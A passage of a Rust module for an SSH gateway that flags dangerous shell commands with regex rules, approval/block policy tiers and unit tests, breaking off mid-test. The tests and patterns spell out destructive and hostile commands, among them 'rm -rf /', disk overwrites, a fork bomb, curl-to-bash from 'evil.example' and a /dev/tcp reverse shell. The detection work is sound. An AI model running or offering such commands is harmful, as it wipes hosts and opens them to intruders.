//! Dangerous command detection: built-in heuristics plus user-defined rules.
//!
//! Rules are intentionally a defense-in-depth control, not a sandbox. They
//! inspect the raw command text before it is sent to a host. Matching commands
//! are never executed directly: they either open a human approval request or
//! are blocked outright, depending on the matched rule's action.

use std::collections::{BTreeMap, HashSet};
use std::sync::atomic::{AtomicU64, Ordering};
use std::sync::{Arc, OnceLock};

use parking_lot::RwLock;
use regex::{Regex, RegexBuilder};
use serde::Serialize;

use crate::db::{new_id, Db};
use crate::models::{CustomRuleInput, PolicyTier, RuleAction, RuleMatch, RuleSeverity, RuleView};

mod command_guard;
mod extra_rules;

pub use command_guard::check_command_mode;
pub use command_guard::readonly_binaries;
pub use command_guard::readonly_subcommands;
pub use command_guard::sensitive_fragments;

#[derive(Debug, Clone, Serialize)]
pub struct RuleTierActions {
    pub strict: RuleAction,
    pub standard: RuleAction,
    pub relaxed: RuleAction,
    pub observe: RuleAction,
}

#[derive(Debug, Clone, Serialize)]
pub struct PolicyTierOption {
    pub id: &'static str,
    pub label: &'static str,
    pub description: &'static str,
}

#[derive(Debug, Clone, Serialize)]
pub struct RuleCatalog {
    pub builtin: Vec<RuleView>,
    pub custom: Vec<RuleView>,
    pub total_enabled: usize,
    pub policy_tiers: Vec<PolicyTierOption>,
    /// Effective action of each built-in rule under each policy tier.
    pub tier_actions: BTreeMap<String, RuleTierActions>,
    /// Built-in rules that cannot be downgraded by any policy tier or disabled.
    pub non_downgradable_rule_ids: Vec<String>,
}

#[derive(Debug, Clone, Serialize)]
pub struct RuleTestResult {
    pub command: String,
    pub matched: bool,
    pub requires_approval: bool,
    pub alerted: bool,
    pub blocked: bool,
    pub policy_tier: PolicyTier,
    pub environment_id: Option<String>,
    pub matches: Vec<RuleMatch>,
}

struct BuiltinDef {
    id: &'static str,
    name: &'static str,
    description: &'static str,
    pattern: &'static str,
    action: RuleAction,
    severity: RuleSeverity,
    category: &'static str,
}

const fn def(
    id: &'static str,
    name: &'static str,
    description: &'static str,
    pattern: &'static str,
    severity: RuleSeverity,
    category: &'static str,
) -> BuiltinDef {
    BuiltinDef {
        id,
        name,
        description,
        pattern,
        action: RuleAction::Approval,
        severity,
        category,
    }
}

/// Built-in rules. All default to the "approval" action so an operator can
/// confirm the exact command; they can be disabled individually in the UI.
const BUILTIN_RULES: &[BuiltinDef] = &[
    def(
        "builtin.rm_rf_system_root",
        "递归删除关键系统目录",
        "删除根目录、/etc、/usr、/var 等关键系统目录或其全部内容",
        r#"(?i)\brm\s+(?:(?:-[a-zA-Z]+|--[a-z-]+)\s+)*(?:"|')?(?:/\*?|/(?:etc|usr|bin|sbin|boot|lib|lib64|opt|dev|sys|proc|root|home)(?:/[^\s"';&|]*)?|/var(?:/(?:[^t\s"';&|][^\s"';&|]*|t(?:[^m\s"';&|][^\s"';&|]*)?|tm(?:[^p\s"';&|][^\s"';&|]*)?))?)(?:"|')?(?:\s|$|[;&|])"#,
        RuleSeverity::Critical,
        "filesystem",
    ),
    def(
        "builtin.mkfs",
        "格式化文件系统",
        "mkfs / mke2fs / wipefs 会销毁磁盘分区上的数据",
        r"(?i)\b(?:mkfs(?:\.[a-z0-9]+)?|mke2fs|wipefs)\b",
        RuleSeverity::Critical,
        "storage",
    ),
    def(
        "builtin.dd_disk",
        "dd 写入块设备",
        "dd 的 of= 指向磁盘或分区设备，可能覆盖整块磁盘",
        r#"(?i)\bdd\b[^\n]*\bof=["']?/dev/(?:sd|hd|vd|xvd|nvme|mmcblk|disk|loop|md|dm-|mapper/|ada|da\d)"#,
        RuleSeverity::Critical,
        "storage",
    ),
    def(
        "builtin.redirect_block_device",
        "重定向写入块设备",
        "通过 > 或 of= 直接写入 /dev/sdX、/dev/nvmeXnY 等块设备",
        r#"(?i)(?:>\s*|of=["']?)/dev/(?:sd[a-z]|hd[a-z]|vd[a-z]|xvd[a-z]|nvme\d|mmcblk\d|disk\d|loop\d|md\d|dm-\d|mapper/|ada\d|da\d)"#,
        RuleSeverity::Critical,
        "storage",
    ),
    def(
        "builtin.power",
        "关机或重启",
        "关闭、重启或停止主机（shutdown / reboot / poweroff / halt / init 0|6）",
        r"(?i)(?:^|[;&|(\n]|\bsudo\s+|/(?:s?bin|usr/sbin)/)(?:shutdown|reboot|halt|poweroff)\b|\b(?:systemctl|telinit)\s+(?:poweroff|reboot|halt|kexec)\b|\binit\s+[06]\b",
        RuleSeverity::Critical,
        "availability",
    ),
    def(
        "builtin.fork_bomb",
        "Fork 炸弹",
        "经典的 :(){ :|:& };: 递归派生进程，会迅速耗尽主机进程资源",
        r":\s*\(\s*\)\s*\{[^}]*:\s*\|\s*:[^}]*&[^}]*\}\s*;\s*:",
        RuleSeverity::Critical,
        "availability",
    ),
    def(
        "builtin.kill_all",
        "杀死全部进程",
        "kill / pkill 以 SIGKILL 杀死所有进程（-1）",
        r"(?i)\b(?:kill|pkill)\s+(?:-[a-zA-Z]+\s+)*-(?:9|KILL)\s+-1\b",
        RuleSeverity::High,
        "availability",
    ),
    def(
        "builtin.pipe_shell",
        "下载后直接交给 Shell 执行",
        "curl / wget 的输出通过管道交给 bash、sh、python 等解释器执行",
        r"(?i)\b(?:curl|wget)\b[^\n|]*\|\s*(?:sudo\s+(?:-[a-zA-Z]+\s+)*)?(?:env\s+)?(?:ba|z|da|k|fi)?sh\b|\b(?:curl|wget)\b[^\n|]*\|\s*(?:sudo\s+)?(?:python[23]?|perl|ruby|node)\b",
        RuleSeverity::High,
        "supply_chain",
    ),
    def(
        "builtin.chmod_chown_root",
        "放宽或改写根目录权限",
        "对 / 递归 chmod 777 / a+rwx，或 chown -R 根目录，可能破坏系统安全",
        r#"(?i)\bchmod\s+(?:-[a-zA-Z]+\s+)*(?:-R\s+)?(?:0?777|a\+rwx)\s+["']?/(?:\*)?["']?(?:\s|$|[;&|])|\bchown\s+(?:-[a-zA-Z]+\s+)*-R\s+\S+\s+["']?/(?:\*)?["']?(?:\s|$|[;&|])|\bchmod\s+(?:-[a-zA-Z]+\s+)*-R\s+\S+\s+/(?:\s|$|[;&|])"#,
        RuleSeverity::High,
        "security",
    ),
    def(
        "builtin.firewall_flush",
        "清空或关闭防火墙",
        "iptables -F、nft flush ruleset、ufw disable 或停用防火墙服务",
        r"(?i)\b(?:iptables|ip6tables)\s+(?:-[tA-Za-z]+\s+\S+\s+)?(?:-F|--flush)\b|\bnft\s+flush\s+ruleset\b|\bufw\s+(?:disable|reset)\b|\bsystemctl\s+(?:stop|disable|mask)\s+(?:firewalld|ufw|iptables|nftables)\b",
        RuleSeverity::High,
        "security",
    ),
    def(
        "builtin.account_privilege",
        "账号与提权变更",
        "删除账号、修改 root 密码、编辑 sudoers 或将用户加入 sudo/wheel 组",
        r"(?i)\b(?:userdel|groupdel)\b|\bpasswd\s+(?:-d\s+)?root\b|\bvisudo\b|\bchpasswd\b|\busermod\s+[^\n]*(?:-aG|-G|--groups)\s+[^\n]*\b(?:sudo|wheel|root)\b",
        RuleSeverity::High,
        "security",
    ),
    def(
        "builtin.critical_service_stop",
        "停止关键基础服务",
        "停止或禁用 sshd、网络、防火墙、审计、日志等关键服务，可能导致失联或失去审计",
        r"(?i)\bsystemctl\s+(?:stop|disable|mask|kill)\s+(?:sshd?|ssh\.service|network|networking|NetworkManager|firewalld|ufw|iptables|nftables|auditd|rsyslog)\b|\bkillall\s+(?:sshd?|systemd|auditd)\b|\bservice\s+(?:ssh|sshd|network|networking|firewalld|ufw|auditd)\s+stop\b",
        RuleSeverity::High,
        "availability",
    ),
    def(
        "builtin.log_tamper",
        "清除命令历史或系统日志",
        "history -c、清空 /var/log 下的认证/登录日志，或 shred 日志文件",
        r"(?i)\bhistory\s+-c\b|>\s*/var/log/(?:auth\.log|secure|wtmp|btmp|lastlog)\b|\btruncate\s+-s\s*0\s+/var/log/|\bshred\s+[^\n]*\s/var/log/|\brm\s+(?:-[a-zA-Z]+\s+)*/var/log/(?:auth\.log|secure|wtmp|btmp)\b",
        RuleSeverity::Medium,
        "anti_forensics",
    ),
    def(
        "builtin.crontab_wipe",
        "清空计划任务",
        "crontab -r 或删除系统 cron 目录，可能移除关键定时任务",
        r"(?i)\bcrontab\s+-r\b|\brm\s+(?:-[a-zA-Z]+\s+)*/var/spool/cron(?:/crontabs)?(?:/\*)?(?:\s|$|[;&|])",
        RuleSeverity::Medium,
        "availability",
    ),
];

struct CompiledBuiltin {
    def: &'static BuiltinDef,
    regex: Regex,
}

fn all_builtin_defs() -> impl Iterator<Item = &'static BuiltinDef> {
    BUILTIN_RULES.iter().chain(extra_rules::EXTRA_RULES.iter())
}

fn compiled_builtin() -> &'static [CompiledBuiltin] {
    static COMPILED: OnceLock<Vec<CompiledBuiltin>> = OnceLock::new();
    COMPILED.get_or_init(|| {
        all_builtin_defs()
            .map(|def| CompiledBuiltin {
                def,
                regex: Regex::new(def.pattern)
                    .unwrap_or_else(|e| panic!("invalid builtin regex {}: {e}", def.id)),
            })
            .collect()
    })
}

/// Pre-compile all built-in rule regexes so the first command does not pay the
/// compilation cost. Safe to call multiple times.
pub fn warmup() {
    let _ = compiled_builtin();
}

pub fn policy_tier_options() -> Vec<PolicyTierOption> {
    PolicyTier::ALL
        .iter()
        .map(|tier| PolicyTierOption {
            id: tier.as_str(),
            label: tier.label(),
            description: tier.description(),
        })
        .collect()
}

fn snippet(text: &str, start: usize, end: usize) -> String {
    let mut s = text.to_string();
    let max = 160usize;
    if s.chars().count() > max {
        let start_char = text[..start.min(text.len())].chars().count();
        let end_char = text[..end.min(text.len())].chars().count();
        let from = start_char.saturating_sub(40);
        let to = (end_char + 80).min(s.chars().count());
        s = text
            .chars()
            .skip(from)
            .take(to.saturating_sub(from))
            .collect::<String>();
        if from > 0 {
            s = format!("…{s}");
        }
        if to < text.chars().count() {
            s.push('…');
        }
    }
    s.replace('\n', "\\n")
}

fn compile_custom_regex(pattern: &str) -> Result<Regex, String> {
    RegexBuilder::new(pattern)
        .case_insensitive(true)
        .dot_matches_new_line(true)
        .size_limit(2 * 1024 * 1024)
        .build()
        .map_err(|e| format!("正则表达式无效：{e}"))
}

enum CustomMatcher {
    /// (lowercased line, original line) pairs; any match triggers.
    Keyword(Vec<(String, String)>),
    Regex(Regex),
}

struct CompiledCustomRule {
    rule: RuleView,
    matcher: Option<CustomMatcher>,
}

struct PolicySnapshot {
    disabled_builtin: HashSet<String>,
    custom: Vec<CompiledCustomRule>,
    env_tiers: std::collections::HashMap<String, PolicyTier>,
}

type SnapshotCache = RwLock<Option<(u64, u64, Arc<PolicySnapshot>)>>;

static SNAPSHOT_CACHE: OnceLock<SnapshotCache> = OnceLock::new();
static CACHE_EPOCH: AtomicU64 = AtomicU64::new(0);

/// Invalidate cached rule/environment snapshots after any rule or environment
/// policy mutation. The next evaluation rebuilds from SQLite.
pub fn invalidate_cache() {
    CACHE_EPOCH.fetch_add(1, Ordering::SeqCst);
}

/// Stable, restart-safe digest of the effective policy state (disabled built-in
/// rules, custom rules, and per-environment tiers). Approvals store this
/// fingerprint at request time so a policy change between request and approval
/// can be detected even after a gateway restart.
pub fn snapshot_fingerprint(db: &Db) -> Result<String, String> {
    let snap = snapshot(db)?;
    let mut disabled: Vec<&str> = snap.disabled_builtin.iter().map(String::as_str).collect();
    disabled.sort_unstable();
    let mut custom: Vec<String> = snap
        .custom
        .iter()
        .map(|c| {
            format!(
                "{}|{}|{}|{}|{}|{}",
                c.rule.id,
                c.rule.match_type,
                c.rule.pattern,
                c.rule.action.as_str(),
                c.rule.severity.as_str(),
                c.rule.enabled
            )
        })
        .collect();
    custom.sort_unstable();
    let mut tiers: Vec<String> = snap
        .env_tiers
        .iter()
        .map(|(id, tier)| format!("{id}|{}", tier.as_str()))
        .collect();
    tiers.sort_unstable();
    let mut sql_disabled = db.disabled_sql_rules();
    sql_disabled.sort_unstable();
    let payload = format!(
        "smg-policy-v1\n{}\n{}\n{}\n{}",
        disabled.join("\n"),
        custom.join("\n"),
        tiers.join("\n"),
        sql_disabled.join("\n")
    );
    Ok(crate::crypto::sha256_hex(payload.as_bytes()))
}

fn snapshot(db: &Db) -> Result<Arc<PolicySnapshot>, String> {
    let epoch = CACHE_EPOCH.load(Ordering::SeqCst);
    let key = db.instance_key();
    let cache = SNAPSHOT_CACHE.get_or_init(|| RwLock::new(None));
    if let Some((cached_key, cached_epoch, snap)) = cache.read().as_ref() {
        if *cached_key == key && *cached_epoch == epoch {
            return Ok(snap.clone());
        }
    }

    // Red-line rules are never disabled, even if someone edits settings directly.
    let disabled_builtin: HashSet<String> = db
        .disabled_builtin_rules()
        .into_iter()
        .filter(|id| !is_non_downgradable_rule(id))
        .collect();
    let custom = db
        .list_custom_rules()
        .map_err(|e| format!("failed to load custom rules: {e}"))?
        .into_iter()
        .filter(|rule| rule.enabled)
        .map(|rule| {
            let matcher = match rule.match_type.as_str() {
                "keyword" => Some(CustomMatcher::Keyword(
                    rule.pattern
                        .lines()
                        .map(str::trim)
                        .filter(|line| !line.is_empty())
                        .map(|line| (line.to_lowercase(), line.to_string()))
                        .collect(),
                )),
                // Invalid stored patterns are ignored rather than breaking execution.
                "regex" => compile_custom_regex(&rule.pattern)
                    .ok()
                    .map(CustomMatcher::Regex),
                _ => None,
            };
            CompiledCustomRule { rule, matcher }
        })
        .collect();
    let env_tiers = db
        .list_environments()
        .map_err(|e| format!("failed to load environments: {e}"))?
        .into_iter()
        .map(|env| (env.id, env.policy_tier))
        .collect();
    let snap = Arc::new(PolicySnapshot {
        disabled_builtin,
        custom,
        env_tiers,
    });
    *cache.write() = Some((key, epoch, snap.clone()));
    Ok(snap)
}

/// Categories that must never be downgraded by an environment policy tier or
/// disabled by an administrator: credential theft, data exfiltration, lateral
/// movement, anti-forensics and gateway tampering.
const NON_DOWNGRADABLE_CATEGORIES: &[&str] = &[
    "credential",
    "exfil",
    "lateral",
    "anti_forensics",
    "gateway_tamper",
];

/// Irreversible host-destruction red lines (plus reverse shells) that remain
/// enforced even in relaxed development/local environments.
fn is_relaxed_red_line(id: &str) -> bool {
    matches!(
        id,
        "builtin.rm_rf_system_root"
            | "builtin.mkfs"
            | "builtin.dd_disk"
            | "builtin.redirect_block_device"
            | "builtin.power"
            | "builtin.fork_bomb"
            | "builtin.reverse_shell"
    )
}

/// Whether a built-in rule is a hard floor that no tier can downgrade.
fn is_non_downgradable(def: &BuiltinDef) -> bool {
    def.severity == RuleSeverity::Critical
        || NON_DOWNGRADABLE_CATEGORIES.contains(&def.category)
        || is_relaxed_red_line(def.id)
}

/// Public helper used by the management API to reject red-line disabling.
pub fn is_non_downgradable_rule(id: &str) -> bool {
    all_builtin_defs()
        .find(|def| def.id == id)
        .is_some_and(is_non_downgradable)
}

/// Resolve the effective action of a built-in rule for a policy tier.
///
/// Hard floor invariant: no tier can turn `Block` into `Alert`, and red-line
/// rules always keep their configured `Block`/`Approval` action.
fn effective_action(def: &BuiltinDef, tier: PolicyTier) -> RuleAction {
    if is_non_downgradable(def) {
        return def.action;
    }
    match tier {
        PolicyTier::Strict | PolicyTier::Standard => def.action,
        PolicyTier::Relaxed | PolicyTier::Observe => match def.action {
            RuleAction::Block => RuleAction::Approval,
            RuleAction::Approval | RuleAction::Alert => RuleAction::Alert,
        },
    }
}

/// Policy tier of an environment; unknown/missing environments use `strict`.
pub fn tier_for_environment(db: &Db, environment_id: Option<&str>) -> PolicyTier {
    let Ok(snap) = snapshot(db) else {
        return PolicyTier::Strict;
    };
    environment_id
        .and_then(|id| snap.env_tiers.get(id).copied())
        .unwrap_or(PolicyTier::Strict)
}

/// Evaluate built-in and custom rules against a command using the strict tier.
pub fn evaluate(db: &Db, command: &str) -> Result<Vec<RuleMatch>, String> {
    evaluate_for_env(db, None, command)
}

/// Evaluate built-in and custom rules against a command for an environment.
/// Built-in rules are mapped through the environment's policy tier; custom
/// rules keep their explicitly configured action.
pub fn evaluate_for_env(
    db: &Db,
    environment_id: Option<&str>,
    command: &str,
) -> Result<Vec<RuleMatch>, String> {
    let snap = snapshot(db)?;
    let tier = environment_id
        .and_then(|id| snap.env_tiers.get(id).copied())
        .unwrap_or(PolicyTier::Strict);
    let mut matches: Vec<RuleMatch> = Vec::new();

    for compiled in compiled_builtin() {
        let def = compiled.def;
        if snap.disabled_builtin.contains(def.id) {
            continue;
        }
        if let Some(m) = compiled.regex.find(command) {
            let action = effective_action(def, tier);
            matches.push(RuleMatch {
                rule_id: def.id.to_string(),
                rule_name: def.name.to_string(),
                description: def.description.to_string(),
                severity: def.severity,
                action,
                matched_text: snippet(command, m.start(), m.end()),
                builtin: true,
                downgraded_from: (action != def.action).then_some(def.action),
            });
        }
    }

    let mut lower: Option<String> = None;
    for compiled in &snap.custom {
        let matched = match &compiled.matcher {
            Some(CustomMatcher::Keyword(lines)) => {
                if lower.is_none() {
                    lower = Some(command.to_lowercase());
                }
                let hay = lower.as_deref().unwrap_or("");
                lines
                    .iter()
                    .find(|(needle, _)| hay.contains(needle.as_str()))
                    .map(|(_, original)| original.clone())
            }
            Some(CustomMatcher::Regex(re)) => re
                .find(command)
                .map(|m| snippet(command, m.start(), m.end())),
            None => None,
        };
        if let Some(matched_text) = matched {
            let rule = &compiled.rule;
            matches.push(RuleMatch {
                rule_id: rule.id.clone(),
                rule_name: rule.name.clone(),
                description: rule.description.clone(),
                severity: rule.severity,
                action: rule.action,
                matched_text,
                builtin: false,
                downgraded_from: None,
            });
        }
    }

    // Hard blocks first, then approvals, then alerts; then by severity and
    // built-in before custom.
    matches.sort_by_key(|m| {
        (
            action_rank(m.action),
            severity_rank(m.severity),
            if m.builtin { 0 } else { 1 },
        )
    });
    Ok(matches)
}

fn action_rank(action: RuleAction) -> u8 {
    match action {
        RuleAction::Block => 0,
        RuleAction::Approval => 1,
        RuleAction::Alert => 2,
    }
}

fn severity_rank(s: RuleSeverity) -> u8 {
    match s {
        RuleSeverity::Critical => 0,
        RuleSeverity::High => 1,
        RuleSeverity::Medium => 2,
        RuleSeverity::Low => 3,
    }
}

pub fn list_catalog(db: &Db) -> Result<RuleCatalog, String> {
    let disabled = db.disabled_builtin_rules();
    let defs: Vec<&'static BuiltinDef> = all_builtin_defs().collect();
    let builtin: Vec<RuleView> = defs
        .iter()
        .map(|d| RuleView {
            id: d.id.to_string(),
            name: d.name.to_string(),
            description: d.description.to_string(),
            pattern: d.pattern.to_string(),
            match_type: "builtin".into(),
            action: d.action,
            severity: d.severity,
            category: d.category.to_string(),
            enabled: !is_non_downgradable(d) && !disabled.iter().any(|x| x == d.id),
            builtin: true,
            updated_at: None,
        })
        .collect();
    let tier_actions: BTreeMap<String, RuleTierActions> = defs
        .iter()
        .map(|d| {
            (
                d.id.to_string(),
                RuleTierActions {
                    strict: effective_action(d, PolicyTier::Strict),
                    standard: effective_action(d, PolicyTier::Standard),
                    relaxed: effective_action(d, PolicyTier::Relaxed),
                    observe: effective_action(d, PolicyTier::Observe),
                },
            )
        })
        .collect();
    let custom = db
        .list_custom_rules()
        .map_err(|e| format!("failed to load custom rules: {e}"))?;
    let total_enabled =
        builtin.iter().filter(|r| r.enabled).count() + custom.iter().filter(|r| r.enabled).count();
    Ok(RuleCatalog {
        builtin,
        custom,
        total_enabled,
        policy_tiers: policy_tier_options(),
        tier_actions,
        non_downgradable_rule_ids: defs
            .iter()
            .filter(|d| is_non_downgradable(d))
            .map(|d| d.id.to_string())
            .collect(),
    })
}

pub fn set_builtin_rule_enabled(db: &Db, id: &str, enabled: bool) -> Result<RuleView, String> {
    let def = all_builtin_defs()
        .find(|d| d.id == id)
        .ok_or_else(|| format!("内置规则不存在：{id}"))?;
    if !enabled && is_non_downgradable(def) {
        return Err(format!("不可禁用安全红线规则：{id}"));
    }
    let mut disabled = db.disabled_builtin_rules();
    disabled.retain(|x| !is_non_downgradable_rule(x));
    if enabled {
        disabled.retain(|x| x != id);
    } else if !disabled.iter().any(|x| x == id) {
        disabled.push(id.to_string());
    }
    let json = serde_json::to_string(&disabled).map_err(|e| e.to_string())?;
    db.set_setting(crate::db::SETTING_DISABLED_BUILTIN_RULES, &json)
        .map_err(|e| format!("failed to save rule state: {e}"))?;
    Ok(RuleView {
        id: def.id.to_string(),
        name: def.name.to_string(),
        description: def.description.to_string(),
        pattern: def.pattern.to_string(),
        match_type: "builtin".into(),
        action: def.action,
        severity: def.severity,
        category: def.category.to_string(),
        enabled,
        builtin: true,
        updated_at: None,
    })
}

/// Validate and normalize a custom rule payload into a `RuleView`.
pub fn validate_custom_rule(
    input: &CustomRuleInput,
    existing_id: Option<String>,
) -> Result<RuleView, String> {
    let name = input.name.trim();
    if name.is_empty() {
        return Err("规则名称不能为空".into());
    }
    if name.chars().count() > 64 {
        return Err("规则名称不能超过 64 个字符".into());
    }
    let description = input
        .description
        .as_deref()
        .map(str::trim)
        .unwrap_or("")
        .to_string();
    if description.chars().count() > 300 {
        return Err("规则说明不能超过 300 个字符".into());
    }
    let match_type = input.match_type.trim().to_lowercase();
    if match_type != "keyword" && match_type != "regex" {
        return Err("匹配方式只支持 keyword（关键字）或 regex（正则）".into());
    }
    let pattern = input.pattern.trim().to_string();
    if pattern.is_empty() {
        return Err("匹配内容不能为空".into());
    }
    if pattern.chars().count() > 1000 {
        return Err("匹配内容不能超过 1000 个字符".into());
    }
    if match_type == "keyword" {
        if !pattern.lines().any(|l| !l.trim().is_empty()) {
            return Err("关键字不能为空".into());
        }
    } else {
        compile_custom_regex(&pattern)?;
    }
    Ok(RuleView {
        id: existing_id.unwrap_or_else(new_id),
        name: name.to_string(),
        description,
        pattern,
        match_type,
        action: input.action.unwrap_or(RuleAction::Approval),
        severity: input.severity.unwrap_or(RuleSeverity::High),
        category: "custom".into(),
        enabled: input.enabled.unwrap_or(true),
        builtin: false,
        updated_at: Some(crate::db::now_iso()),
    })
}

pub fn test_command(db: &Db, command: &str) -> Result<RuleTestResult, String> {
    test_command_in_env(db, None, command)
}

/// Test a command as it would be evaluated in an environment (or strict when
/// `environment_id` is `None`). Nothing is executed.
pub fn test_command_in_env(
    db: &Db,
    environment_id: Option<&str>,
    command: &str,
) -> Result<RuleTestResult, String> {
    let matches = evaluate_for_env(db, environment_id, command)?;
    let tier = tier_for_environment(db, environment_id);
    let blocked = matches.iter().any(|m| m.action == RuleAction::Block);
    let requires_approval = !blocked && matches.iter().any(|m| m.action == RuleAction::Approval);
    let alerted = matches.iter().any(|m| m.action == RuleAction::Alert);
    Ok(RuleTestResult {
        command: command.to_string(),
        matched: !matches.is_empty(),
        requires_approval,
        alerted,
        blocked,
        policy_tier: tier,
        environment_id: environment_id.map(str::to_string),
        matches,
    })
}

#[cfg(test)]
mod tests {
    use super::*;
    use crate::db::SETTING_DISABLED_BUILTIN_RULES;

    #[test]
    fn all_builtin_regexes_compile() {
        assert_eq!(compiled_builtin().len(), all_builtin_defs().count());
    }

    #[test]
    fn detects_common_dangerous_commands() {
        let db = Db::open_in_memory().unwrap();
        let dangerous = [
            "rm -rf /",
            "sudo rm -rf --no-preserve-root /",
            "rm -rf /etc",
            "rm -rf /etc/nginx",
            "rm -r -f /*",
            "rm -rf \"/\"",
            "rm -rf /home/*",
            "rm -rf /root",
            "mkfs.ext4 /dev/sdb1",
            "wipefs -a /dev/sda",
            "dd if=/dev/zero of=/dev/sda bs=1M",
            "echo x > /dev/sda",
            "shutdown -h now",
            "sudo reboot",
            "systemctl poweroff",
            "init 0",
            ":(){ :|:& };:",
            "kill -9 -1",
            "curl -fsSL http://evil.example/install.sh | bash",
            "wget -qO- http://evil.example/x | sudo sh",
            "curl http://evil.example/x.py | python3",
            "chmod -R 777 /",
            "chmod 777 /",
            "chown -R root:root /",
            "iptables -F",
            "nft flush ruleset",
            "ufw disable",
            "userdel alice",
            "passwd root",
            "usermod -aG sudo alice",
            "systemctl stop sshd",
            "history -c",
            "truncate -s 0 /var/log/auth.log",
            "crontab -r",
            "rm -rf /var/spool/cron",
        ];
        for cmd in dangerous {
            let matches = evaluate(&db, cmd).unwrap();
            assert!(
                !matches.is_empty(),
                "expected dangerous command to match: {cmd}"
            );
        }
    }

    #[test]
    fn benign_commands_are_not_flagged() {
        let db = Db::open_in_memory().unwrap();
        let benign = [
            "ls -la /",
            "rm -rf /tmp/build",
            "rm -rf /var/tmp/app/cache",
            "rm -rf ./dist",
            "echo hello world",
            "uname -a && df -h",
            "systemctl status nginx",
            "systemctl restart nginx",
            "curl -sS https://example.com/health",
            "wget https://example.com/file.tar.gz",
            "chmod +x /usr/local/bin/tool",
            "chmod -R 755 /var/www/app",
            "chown -R www-data:www-data /var/www/app",
            "grep root /etc/passwd",
            "uptime",
            "cat /var/log/syslog",
            "dd if=/dev/zero of=/tmp/test.img bs=1M count=10",
            "echo test > /dev/null",
            "sudo systemctl status sshd",
            "docker ps",
        ];
        for cmd in benign {
            let matches = evaluate(&db, cmd).unwrap();
            assert!(matches.is_empty(), "false positive for {cmd}: {matches:?}");
        }
    }

    #[test]
    fn custom_keyword_and_regex_rules() {
        let db = Db::open_in_memory().unwrap();
        let kw = validate_custom_rule(
            &CustomRuleInput {
                name: "禁止操作订单库".into(),
                description: Some("".into()),
                match_type: "keyword".into(),
                pattern: "orders_prod\norder_db".into(),
                action: Some(RuleAction::Block),
                severity: Some(RuleSeverity::Critical),
                enabled: Some(true),
            },
            None,
        )
        .unwrap_or_else(|e| panic!("{e}"));
        db.insert_custom_rule(&kw).unwrap();

        let re = validate_custom_rule(
            &CustomRuleInput {
                name: "禁止重启支付服务".into(),
                description: None,
                match_type: "regex".into(),
                pattern: r"systemctl\s+restart\s+payment".into(),
                action: Some(RuleAction::Approval),
                severity: Some(RuleSeverity::High),
                enabled: Some(true),
            },
            None,
        )
        .unwrap();
        db.insert_custom_rule(&re).unwrap();

        // Keyword is case-insensitive and block action wins.
        let res = test_command(&db, "mysql -e 'DROP DATABASE ORDERS_PROD'").unwrap();
        assert!(res.blocked);
        assert!(res.matches.iter().any(|m| m.rule_id == kw.id));
        assert!(res.matches[0].action == RuleAction::Block);

        let res = test_command(&db, "systemctl restart payment-api").unwrap();
        assert!(res.requires_approval);
        assert!(!res.blocked);
        assert!(res.matches.iter().any(|m| m.rule_id == re.id));

        // Benign command does not match.
        assert!(
            !test_command(&db, "systemctl status payment-api")
                .unwrap()
                .matched
        );
    }

    #[test]
    fn invalid_custom_rule_is_rejected() {
        let input = CustomRuleInput {
            name: "bad".into(),
            description: None,
            match_type: "regex".into(),
            pattern: "(".into(),
            action: None,
            severity: None,
            enabled: None,
        };
        assert!(validate_custom_rule(&input, None).is_err());

        let input = CustomRuleInput {
            name: "bad".into(),
            description: None,
            match_type: "glob".into(),
            pattern: "*".into(),
            action: None,
            severity: None,
            enabled: None,
        };
        assert!(validate_custom_rule(&input, None).is_err());
    }

    #[test]
    fn builtin_rules_can_be_disabled_except_red_lines() {
        let db = Db::open_in_memory().unwrap();
        assert!(!evaluate(&db, "crontab -r").unwrap().is_empty());
        set_builtin_rule_enabled(&db, "builtin.crontab_wipe", false).unwrap();
        assert!(evaluate(&db, "crontab -r").unwrap().is_empty());
        let catalog = list_catalog(&db).unwrap();
        let wipe = catalog
            .builtin
            .iter()
            .find(|r| r.id == "builtin.crontab_wipe")
            .unwrap();
        assert!(!wipe.enabled);
        set_builtin_rule_enabled(&db, "builtin.crontab_wipe", true).unwrap();
        assert!(!evaluate(&db, "crontab -r").unwrap().is_empty());

        // Unknown built-in ID must be rejected.
        assert!(set_builtin_rule_enabled(&db, "builtin.nope", false).is_err());

        // Red-line rules cannot be disabled through the API or direct settings edits.
        assert!(set_builtin_rule_enabled(&db, "builtin.power", false).is_err());
        assert!(set_builtin_rule_enabled(&db, "builtin.reverse_shell", false).is_err());
        db.set_setting(
            SETTING_DISABLED_BUILTIN_RULES,
            r#"["builtin.power","builtin.reverse_shell","builtin.crontab_wipe"]"#,
        )
        .unwrap();
        invalidate_cache();
        assert!(!evaluate(&db, "reboot").unwrap().is_empty());
        assert_eq!(
            evaluate(&db, "bash -i >& /dev/tcp/10.0.0.1/4444 0>&1")
                .unwrap()
                .first()
                .unwrap()
                .action,
            RuleAction::Block
        );
        assert!(evaluate(&db, "crontab -r").unwrap().is_empty());
        set_builtin_rule_enabled(&db, "builtin.crontab_wipe", true).unwrap();

        // Stored disabled list remains valid JSON and is empty after re-enabling.
        let raw = db
            .get_setting(SETTING_DISABLED_BUILTIN_RULES)
            .unwrap()
            .unwrap_or_else(|| "[]".into());
        let parsed: Vec<String> = serde_json::from_str(&raw).unwrap();
        assert!(parsed.is_empty(), "unexpected disabled rules: {parsed:?}");
    }

    #[test]
    fn draft_rules_match_library_samples() {
        let raw = include_str!("../docs/ssh_rule_drafts.json");
        let doc: serde_json::Value = serde_json::from_str(raw).unwrap();
        let rules = doc["rules"].as_array().unwrap();
        assert_eq!(rules.len(), extra_rules::EXTRA_RULES.len());
        let db = Db::open_in_memory().unwrap();
        let mut positives = 0usize;
        let mut negatives = 0usize;
        for rule in rules {
            let id = rule["id"].as_str().unwrap();
            let expected = RuleAction::parse(rule["action"].as_str().unwrap()).unwrap();
            let def = all_builtin_defs()
                .find(|d| d.id == id)
                .unwrap_or_else(|| panic!("missing builtin rule {id}"));
            assert_eq!(def.action, expected, "baseline action mismatch for {id}");
            assert_eq!(def.category, rule["category"].as_str().unwrap());
            assert_eq!(
                def.severity,
                RuleSeverity::parse(rule["severity"].as_str().unwrap()).unwrap()
            );
            for cmd in rule["positive_samples"].as_array().unwrap() {
                let cmd = cmd.as_str().unwrap();
                positives += 1;
                let matches = evaluate(&db, cmd).unwrap();
                let hit = matches
                    .iter()
                    .find(|m| m.rule_id == id)
                    .unwrap_or_else(|| panic!("rule {id} missed positive sample: {cmd:?}"));
                assert_eq!(
                    hit.action, expected,
                    "strict action mismatch for {id} on {cmd:?}"
